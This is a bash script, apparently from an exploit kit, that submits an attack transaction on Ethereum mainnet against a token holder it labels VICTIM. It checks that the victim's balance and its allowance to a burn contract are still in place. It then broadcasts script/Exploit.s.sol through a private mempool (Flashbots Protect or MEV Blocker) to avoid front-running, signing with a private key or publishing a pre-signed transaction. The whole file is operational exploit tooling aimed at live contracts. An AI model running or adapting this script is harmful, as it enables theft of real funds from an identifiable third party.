#!/usr/bin/env bash
# Private-mempool submission for EX-38. DEFAULTS TO DRY-RUN; requires CONFIRM_BROADCAST=YES.
# EVM mainnet: use Flashbots Protect (REDACTED/fast) or MEV Blocker (https://rpc.mevblocker.io).
# IMPORTANT: burnToETH requires tx.origin == msg.sender (EOA), so the sender must be a plain EOA, not a contract.
set -euo pipefail
cd "$(dirname "$0")"
if [ "${1:-}" != "--send" ]; then
  echo "DRY-RUN default: running guarded dry-run (pass --send with CONFIRM_BROADCAST=YES to submit privately)"
  exec ./run.sh --dry-run
fi
RPC_URL="${RPC_URL:?export RPC_URL}"
PRIVATE_RPC_URL="${PRIVATE_RPC_URL:-REDACTED/fast}"
if [ "${CONFIRM_BROADCAST:-}" != "YES" ]; then echo "ABORT: set CONFIRM_BROADCAST=YES"; exit 1; fi
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "1" ]; then echo "ABORT: chain-id=$CHAIN_ID expected 1"; exit 1; fi
BDI="0x0309c98B1bffA350bcb3F9fB9780970CA32a5060"
BURN="0xae0D0fd7aBba7001A89ce5aa99C2514Da71bD89f"
VICTIM="0x1ECe8DD7CC65c7999B7890FB2719249609E94C56"
VBAL="$(cast call "$BDI" "balanceOf(address)(uint256)" "$VICTIM" --block latest --rpc-url "$RPC_URL" | awk '{print $1}')"
VALLOW="$(cast call "$BDI" "allowance(address,address)(uint256)" "$VICTIM" "$BURN" --block latest --rpc-url "$RPC_URL" | awk '{print $1}')"
if [ "$VBAL" -le 0 ] || [ "$VALLOW" -le 0 ]; then echo "ABORT: victim balance/allowance gone"; exit 1; fi
if [ -n "${SIGNED_TX_FILE:-}" ]; then
  echo "== publish signed raw tx via configured private RPC endpoint =="
  cast publish --rpc-url "$PRIVATE_RPC_URL" "$(cat "$SIGNED_TX_FILE")"
else
  : "${PRIVATE_KEY:?export PRIVATE_KEY (or set SIGNED_TX_FILE with a locally signed raw tx)}"
  echo "== private submit via configured private RPC endpoint (Flashbots Protect / MEV Blocker) =="
  forge script script/Exploit.s.sol:ExploitScript \
    --rpc-url "$PRIVATE_RPC_URL" --broadcast --private-key "$PRIVATE_KEY" -vv
fi
